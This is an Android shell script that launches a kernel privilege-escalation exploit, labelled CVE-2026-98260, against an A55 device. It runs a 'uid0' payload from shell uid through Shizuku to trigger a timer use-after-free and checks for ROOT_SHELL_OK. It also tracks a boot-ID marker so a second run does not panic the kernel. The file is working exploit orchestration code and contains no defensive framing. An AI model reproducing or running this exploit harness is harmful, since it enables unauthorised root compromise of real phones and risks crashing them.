#!/system/bin/sh
# CVE-2026-98260 A55 entry, executed as shell (uid 2000) through Shizuku.
# The uid0 payload performs the exec-victim timer UAF and prints ROOT_SHELL_OK.
set -u

D=$(cd "$(dirname "$0")" && pwd)
BOOT_ID=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
[ -n "$BOOT_ID" ] || BOOT_ID=unknown
PARKED="$D/PARKED"
KREL=$(uname -r)

echo "CVE-2026-98260 A55 uid=$(id -u) selinux=$(getenforce) kernel=$KREL"

# A parked payload holds a stale timer zombie.  Reaping it panics the kernel,
# so a new run in the same boot must be refused.  After a real reboot the
# marker is stale and can be removed.
if [ -f "$PARKED" ]; then
    if [ "$(cat "$PARKED" 2>/dev/null)" = "$BOOT_ID" ]; then
        echo "FAIL=parked_zombie (same boot already holds a stale timer; reboot required)"
        exit 1
    fi
    rm -f "$PARKED"
fi
if [ ! -x "$D/uid0" ]; then
    echo "FAIL=missing_uid0"
    exit 1
fi

LOG="$D/run_a55.log"
: > "$LOG"
CVE_PARKED_FILE="$PARKED" "$D/uid0" > "$LOG" 2>&1 &
pid=$!
ok=0
held=0
seen=0
rc=0

flush_lines() {
    total=$(wc -l < "$LOG" 2>/dev/null)
    [ -n "$total" ] || total=0
    if [ "$total" -gt "$seen" ]; then
        tail -n +$((seen + 1)) "$LOG" | head -n $((total - seen))
        seen=$total
    fi
}

while :; do
    flush_lines
    if grep -q '^ROOT_SHELL_OK$' "$LOG" 2>/dev/null; then
        ok=1
    fi
    if [ -f "$PARKED" ] && [ "$(cat "$PARKED" 2>/dev/null)" = "$BOOT_ID" ]; then
        held=1
    fi
    if grep -q '^PARKED=1$' "$LOG" 2>/dev/null; then
        held=1
        printf '%s\n' "$BOOT_ID" > "$PARKED" 2>/dev/null || true
    fi
    if [ "$held" = 1 ]; then
        # Do not wait for or kill a parked keeper; it must stay alive.
        break
    fi
    if ! kill -0 "$pid" 2>/dev/null; then
        wait "$pid"
        rc=$?
        flush_lines
        break
    fi
    sleep 1
done

if [ "$held" = 1 ]; then
    echo "PARKED=1"
    if [ "$ok" = 1 ]; then
        echo "A55 payload reached uid 0 but is holding a stale timer zombie"
        echo DONE
    else
        echo "FAIL=a55_parked"
    fi
    exit 0
fi

if [ "$ok" = 1 ] && [ "$rc" = 0 ]; then
    echo DONE
    exit 0
fi
if [ "$ok" = 1 ]; then
    echo "FAIL=a55_child_rc_$rc"
    exit 1
fi
echo "FAIL=a55_no_root (rc=$rc)"
exit 1
